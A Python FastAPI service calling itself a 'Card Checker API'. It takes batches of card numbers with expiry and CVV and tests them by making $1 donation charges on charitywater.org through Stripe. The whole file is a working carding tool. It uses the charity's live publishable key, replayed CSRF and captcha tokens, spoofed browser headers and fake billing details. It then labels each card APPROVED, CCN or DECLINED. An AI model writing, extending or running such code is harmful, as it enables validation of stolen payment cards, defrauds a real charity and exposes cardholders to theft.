from fastapi import FastAPI, HTTPException
from fastapi.middleware.cors import CORSMiddleware
import aiohttp
import asyncio
import json
import re
import time

app = FastAPI()

# Allow CORS for all origins (adjust in production)
app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_methods=["*"],
    allow_headers=["*"],
)

# --- Card Checker Config ---
DOMAIN = "https://www.charitywater.org"
PK = "pk_live_51049Hm4QFaGycgRKpWt6KEA9QxP8gjo8sbC6f2qvl4OnzKUZ7W0l00vlzcuhJBjX5wyQaAJxSPZ5k72ZONiXf2Za00Y1jRrMhU"

# CCN patterns - only for CVV/CVC related errors
CCN_patterns = [
    'security code is incorrect',
    'incorrect_cvc',
    'cvc_check_failed',
    'Gateway Rejected: cvv',
    'Card Issuer Declined CVV',
    'cvc was incorrect',
    'cvc code is invalid',
    'cvc number is invalid',
    'invalid cvc',
    'cvc_declined',
]

# Success patterns for Stripe
SUCCESS_patterns = [
    'succeeded',
    'successful',
    'completed',
    'thank you',
    'payment completed',
    'payment successful',
    'payment succeeded',
    'charge succeeded',
    'Your payment was successful',
    'Your donation has been processed',
]

def parseX(data, start, end):
    try:
        star = data.index(start) + len(start)
        last = data.index(end, star)
        return data[star:last]
    except ValueError:
        return None

async def make_request(session, url, method="POST", headers=None, data=None, timeout=30, retries=3):
    """Enhanced request function with retry logic and better error handling"""
    for attempt in range(retries):
        try:
            async with session.request(
                method,
                url,
                headers=headers,
                data=data,
                timeout=aiohttp.ClientTimeout(total=timeout),
                ssl=False  # Bypass SSL issues
            ) as response:
                text = await response.text()
                return response.status, text
        except asyncio.TimeoutError:
            if attempt < retries - 1:
                await asyncio.sleep(2 ** attempt)  # Exponential backoff
                continue
            return 408, "Request timeout"
        except aiohttp.ClientError as e:
            if attempt < retries - 1:
                await asyncio.sleep(1)
                continue
            return 0, f"Client error: {str(e)}"
        except Exception as e:
            if attempt < retries - 1:
                await asyncio.sleep(1)
                continue
            return 0, f"Request failed: {str(e)}"
    
    return 0, "Max retries exceeded"

async def ppc(card):
    try:
        parts = card.split("|")
        if len(parts) != 4:
            return json.dumps({"error": "Invalid card format"})
            
        cc, mon, year, cvv = parts
        year = year[-2:] if len(year) == 4 else year

        # Validate card number
        if not re.match(r'^\d{16}$', cc):
            return json.dumps({"error": "Invalid card number"})
        
        # Create session with better configuration
        connector = aiohttp.TCPConnector(
            limit=10,
            limit_per_host=5,
            ttl_dns_cache=300,
            use_dns_cache=True,
            ssl=False  # Disable SSL verification to avoid cert issues
        )
        
        async with aiohttp.ClientSession(connector=connector) as session:
            # Step 1: Create payment method with Stripe (with retry logic)
            status1, resp1 = await make_request(
                session,
                url="https://api.stripe.com/v1/payment_methods",
                method="POST",
                headers={
                    'accept': 'application/json',
                    'accept-language': 'en-US,en;q=0.9',
                    'content-type': 'application/x-www-form-urlencoded',
                    'origin': 'https://js.stripe.com',
                    'referer': 'https://js.stripe.com/',
                    'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Safari/537.36',
                },
                data=f'type=card&billing_details[address][city]=New+york&billing_details[address][country]=IN&billing_details[address][line1]=A27+shsh&billing_details[email]=xavhsu27%40gmail.com&billing_details[name]=John+Smith&card[number]={cc}&card[cvc]={cvv}&card[exp_month]={mon}&card[exp_year]={year}&guid=090145d7-183a-44a1-9fac-2c2ee7762a395bb665&muid=3bd1f188-220f-4822-b7fa-2151afa3ab8a89f811&sid=e8a0a1fe-11fb-4bb6-aa5f-e5d954204cdf9621a5&payment_user_agent=stripe.js%2F7eb76afb12%3B+stripe-js-v3%2F7eb76afb12%3B+card-element&referrer=https%3A%2F%2Fwww.charitywater.org&time_on_page=48597&client_attribution_metadata[client_session_id]=669fb863-2872-423d-8cef-00cd7b74b142&client_attribution_metadata[merchant_integration_source]=elements&client_attribution_metadata[merchant_integration_subtype]=card-element&client_attribution_metadata[merchant_integration_version]=2017&key={PK}&radar_options[hcaptcha_token]=P1_eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJwZCI6MCwiZXhwIjoxNzUyODQxNzY5LCJjZGF0aIjoiVnBtOElXaHpnSjlHNUo3bDc5ZCtYa2pEck16UlpsMHJvb25OWXF1ZUpBcTZvTVltbktLRUZPa1IzQ0U0WmZJTjRSV1Q0S2N1Ui9FVUxwaUpTemh4MFVQaWpyaHZSazZVNC95MTExVkQzKzFhWDNva1lVODA3aFhPSWNFUlFNZXp0L0FRdWwwWVVGZ0hLZk11SWoyNDhxTDhQL2JsNjFROFRQQS9zayt4cE9WY3ZiNWVuRCs4MFRUZ0hJVzdEcDg0dTIySUY3TUNiUE9NbGRieCIsInBhc3NrZXkiOiJMaHdjR3NucHhXQmo1WS9pK1M0bEFlMGs1NTBQem9oTXpDeHh6c2FPbmMwczE5MzlzZjZxanVHT1dyVVRMWFpLS2dVWllGcW9TR0QzUjR1bjNxM3FMcmkwY0NMVk9DTjdLSW5ibjFYWFGUUENkajN4YldTT0ZEUjQ4MDhOeEtuNmlvRXZFaGhmZk1BTDZ4aDBxZ2Y4eUYwUDU2eU1tdmZaUTB4eDZoaUJUbmtmYTBHZjhBUG43WHFTUDlYMXVQMUR0REdWaGVGS3VlcGFjOUJUUHVXNHU5dUs1b1lsR0diSTg4bzBuV1hzUk84UnA1S0QzMU91VzEvbm9ETFA1Q3A3cTBSakdiVXhvWEJCaTMvMVlQcXdwUTBlcHdCMEwzbGliN0VNRi9Ka2tsRXBoYXBsZ1RRNUFuQk16dFhjMzVPT2Vid2Zma0lJR3VHOUkyWUhEaGpOL3lCbjI5VkU2WG50RGJOUUU3bElqemNhOWx3bzlmSDVTUTFPS3V6RGRTclVsV2w3a2NHamJhellsQTNNLyt1WnRrcVIvaGNYcTVJd2xIbnBGZnFlUy9DbWhqaUZYTHBDWmt5Sm5QOURxeSs2cFh6VkJEMnZ5V1VCNDhXUnl2eWpadkRCNXkxWFFMTHB1L2c3VzhQbUJ6TDV2emxZOTlsS1BFaERKdWE1dkZ2L2s3SzNMY2s5aDYxT2l3b2tjSUJ0djV5MFBleW5tTVZZVEd5UlN4Ky9HRmowTmNKUDZISkJFdGxKdkNvcnhId3pNSE9GUjNpSW9iT3d3aVdRVjd0MjVFOFh4Mm5ibVZZN0RQMnNkMTVNVWIzN0JqSjNsOCt2Z2tkRHlrMEk5SExMNFU3Qjd2S3cyT05OWEl0WUJ2blVRNXJzc2Y1SjUzZE5lMkhyNjE0OE1oSnFuaVFxWmdpYXFEZWFhSWRnZmZ0dzZPNmZSQ3R6UnI2RnZORjFDZkhwLzQ2aENlc0hTcHdnS2RGZ0dMZkIxeWZoSDNkdXdkRldTNEJPTkVlM2lLdXI4d3hBeUJBREhrb0tOQ2tLc2IyV2I1ZG9tOHJsQmhldWJBOElMb1Z5alB3YStXVWJRVnRoZ2xkY3pDRjdQaGJwYjhMMFpGeUlzWERqcndVVXhwOEljaHZFNWpLaWl4S2w0OWEwenlCWmh6ZTBnZ09YaDhrYzd5R2FPU0NsWm05RzlpYk91cmhQcnpGZU5uNmhKTE8vU25uZnBtL0RiR3EwZkx1d28vVE9wdE43dnJnUEFNTmZCVGg3UVY4RytPd1JoU1lVdUEwVllpbExvY1J5U3R0Wm5xYVdMUldscGdoSE1WY05xdnNKeEJHZXkrVUpuRkhlWmxmQ3JRRlg3dWErUWI2NUxzSE16eTk2TmpHNnh1SFUycDJJdEZ5UFBTMUUwK2NKMUtsd25xbTRtc3ZJRGdvVi9ZT0xjdjhOWklxM2JHdmZDSTdsK25pc3JvZ0lIcjlWNGh2eE9FOWFVMUt6dnFwa053TnU5VU5xeVpKRGhRVDhwMklGWERpcWZVSTc4ODllTXFXVUhXdTFpR1RiT0RPUTEzQmNZS3pnSCtKM24zU0k4Y2V4YjVtTHVsaTZ1Y05uZk9sSFVBdVdsNlVvSG1Fc2J4TGRYdGZBQUFwL29ncFZ1VUd4a1Uvc2l4UUlCMEZ6NjN5YlA3RmR2aVdkZzhreHpqTHhmeFdwRDlFSTdOcnk5ZUU1d1pVbVR0VlZUUFRQTGx3OWdTZVpyVWpLQThldFF1ekl5RHIzcjNMeXZvUjdqTldhT01WaGR1bXlLQjVPWGptVkJSeWNXM25sUDZRVWFvYUMvUXZGb0hUWjJXakJuZm84OGZYdCt5Ky9hQ3FGN2E1VjYwTGVXclRZeXN1UFkyY2ZKOGY5NG1WWHEvMUwzU3RXTGVHOVM5SERVQGVaV1h3NGZWMVh5NFRqcFhrSkxQakt0QTZoUkM5STZFMlFwczRuY2IrNytPSDFUYzVvUktrdVZjK0ppWiphbE1DLzJpWXgrT3gvZXJ5eU9MekdjMHJPOS9hVXhuRGsxanJTa3I5cFJlVzNpbHpiU0R3R0gwejdYQVAvbW9LcHowK3V4dlBncEdUYUoyb2lNSjhEaE44OEgxYkVSNTVjbklGdWJNakVoU2FydlAyNE9sUHpPcFhoVVB5cmp4Y0RSeEdnOThhSEZPQm9OdXhIZTZFQmVUdFNrTjlDSzJmRTNXMEhIVFVsTStLS2JmVmw3SDR0K293N2Z1bStyUT09Iiwia3IiOiI0YTU2MzE0MCIsInNoYXJkX2lkIjoyNTkxODkzNTl9Lm5OQjdlUnhHMmstYmVtbmpFSVR4dDY2Y1htQmJTN3djcUNhQWp4WmJIc2s',
                timeout=30,
                retries=3
            )
            
            if status1 not in [200, 201]:
                # Return exact Stripe error response
                return resp1
                
            try:
                payment_data = json.loads(resp1)
                pmid = payment_data.get("id")
            except:
                pmid = parseX(resp1, '"id": "', '"')
                
            if not pmid:
                return json.dumps({"error": {"message": "Payment method creation failed", "code": "pm_creation_failed"}})
            
            # Add delay to prevent rate limiting
            await asyncio.sleep(1)
            
            # Step 2: Process donation
            status2, resp2 = await make_request(
                session,
                url=f"{DOMAIN}/donate/stripe",
                method="POST",
                headers={
                    'accept': '*/*',
                    'accept-language': 'en-GB',
                    'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                    'origin': DOMAIN,
                    'referer': f"{DOMAIN}/",
                    'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Mobile Safari/537.36',
                    'x-csrf-token': 'G6M57A4FuXbsZPZSEK0MAEXhL_9EluoMxuHDF8qR5JDhDtqmBmygTdfZJX5x2RQg-yCWAn2llWRv4oGe8yu04A',
                    'x-requested-with': 'XMLHttpRequest',
                },
                data={
                    'country': 'us',
                    'payment_intent[email]': 'xavh7272u27@gmail.com',
                    'payment_intent[amount]': '1',
                    'payment_intent[currency]': 'usd',
                    'payment_intent[metadata][donation_kind]': 'water',
                    'payment_intent[payment_method]': pmid,
                    'disable_existing_subscription_check': 'false',
                    'donation_form[amount]': '1',
                    'donation_form[comment]': '',
                    'donation_form[display_name]': '',
                    'donation_form[email]': 'xavh7272u27@gmail.com',
                    'donation_form[name]': 'John',
                    'donation_form[payment_gateway_token]': '',
                    'donation_form[payment_monthly_subscription]': 'false',
                    'donation_form[surname]': 'Smith',
                    'donation_form[campaign_id]': 'a5826748-d59d-4f86-a042-1e4c030720d5',
                    'donation_form[setup_intent_id]': '',
                    'donation_form[subscription_period]': '',
                    'donation_form[metadata][donation_kind]': 'water',
                    'donation_form[metadata][email_consent_granted]': 'true',
                    'donation_form[metadata][full_donate_page_url]': 'https://www.charitywater.org/#give',
                    'donation_form[metadata][phone_number]': '',
                    'donation_form[metadata][plaid_account_id]': '',
                    'donation_form[metadata][plaid_public_token]': '',
                    'donation_form[metadata][uk_eu_ip]': 'false',
                    'donation_form[metadata][url_params][touch_type]': '1',
                    'donation_form[metadata][session_url_params][touch_type]': '1',
                    'donation_form[metadata][with_saved_payment]': 'false',
                    'donation_form[address][address_line_1]': 'A27 shsh',
                    'donation_form[address][address_line_2]': '',
                    'donation_form[address][city]': 'New york',
                    'donation_form[address][country]': 'IN',
                    'donation_form[address][zip]': '10001',
                },
                timeout=45,  # Longer timeout for donation processing
                retries=2
            )
            
            # Return exact donation response
            return resp2
            
    except Exception as e:
        return json.dumps({"error": {"message": f"Processing error: {str(e)}", "code": "processing_error"}})

def parse_result(result):
    try:
        # First try to parse as JSON
        try:
            data = json.loads(result)
            
            if "error" in data:
                error_msg = data["error"]
                if isinstance(error_msg, dict):
                    message = error_msg.get("message", "Unknown error")
                    code = error_msg.get("code", "unknown")
                else:
                    message = str(error_msg)
                    code = "unknown"
                
                # Check for CCN if it's specifically CVV/CVC related
                message_lower = message.lower()
                if any(pattern.lower() in message_lower for pattern in CCN_patterns):
                    return "CCN", message
                else:
                    # Return DECLINED with exact message for all other errors
                    return "DECLINED", message
                    
            # Check for success indicators
            if (data.get("success") or 
                data.get("status") == "succeeded" or
                data.get("outcome", {}).get("type") == "authorized" or
                data.get("paid") is True or
                data.get("captured") is True):
                return "APPROVED", "𝘛𝘩𝘢𝘯𝘬 𝘺𝘰𝘶 𝘧𝘰𝘳 𝘺𝘰𝘶𝘳 𝘥𝘰𝘯𝘢𝘵𝘪𝘰𝘯"
                
            # If no error but also no clear success, return the raw response
            return "DECLINED", str(data)
            
        except json.JSONDecodeError:
            # If not JSON, treat as plain text
            result_lower = result.lower()
            
            # Check for CCN if specifically CVV related
            if any(pattern.lower() in result_lower for pattern in CCN_patterns):
                return "CCN", result
            
            # Check for success patterns
            if any(pattern.lower() in result_lower for pattern in SUCCESS_patterns):
                return "APPROVED", "𝘛𝘩𝘢𝘯𝘬 𝘺𝘰𝘶 𝘧𝘰𝘳 𝘺𝘰𝘶𝘳 𝘥𝘰𝘯𝘢𝘵𝘪𝘰𝘯"
            else:
                # Return as DECLINED with exact message
                return "DECLINED", result
                
    except Exception as e:
        return "ERROR", f"Parse error: {str(e)}"

@app.get("/check")
async def check_card(cc: str):
    """
    Check a credit card using the format: cc|mm|yyyy|cvv
    Example: /check?cc=4111111111111111|12|2025|123
    """
    if not cc:
        raise HTTPException(status_code=400, detail="Card parameter is required")
    
    result = await ppc(cc)
    status, message = parse_result(result)
    
    return {"status": status, "response": message}

@app.get("/")
async def root():
    return {"message": "Card Checker API is running. Use /check?cc=card_number|mm|yyyy|cvv"}

if __name__ == "__main__":
    import uvicorn
    uvicorn.run(app, host="0.0.0.0", port=8000)